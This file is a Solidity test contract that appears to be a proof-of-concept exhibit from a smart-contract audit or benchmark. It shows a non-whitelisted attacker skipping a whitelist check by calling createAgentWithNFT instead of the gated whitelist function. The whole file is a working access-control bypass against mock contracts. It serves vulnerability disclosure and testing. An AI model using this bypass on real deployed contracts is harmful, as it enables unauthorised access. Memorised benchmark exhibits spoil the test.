// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L00_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private attacker;

    function _setupNFT() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
    }

    function _assertWhitelistPathReverts() private {
        bytes32 pid = keccak256("whitelistProject");
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithWhitelistUsers.selector,
            pid,
            "proposal",
            address(0),
            "server",
            2
        );
        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(data);
        assertFalse(ok, "whitelist path should revert");
    }

    function _bypassViaNFT() private {
        bytes32 pid = keccak256("bypassProject");
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            pid,
            "proposal",
            address(0),
            "server",
            1
        );
        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "no deployment request stored"
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupNFT();
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");
        _assertWhitelistPathReverts();
        _bypassViaNFT();
    }
}
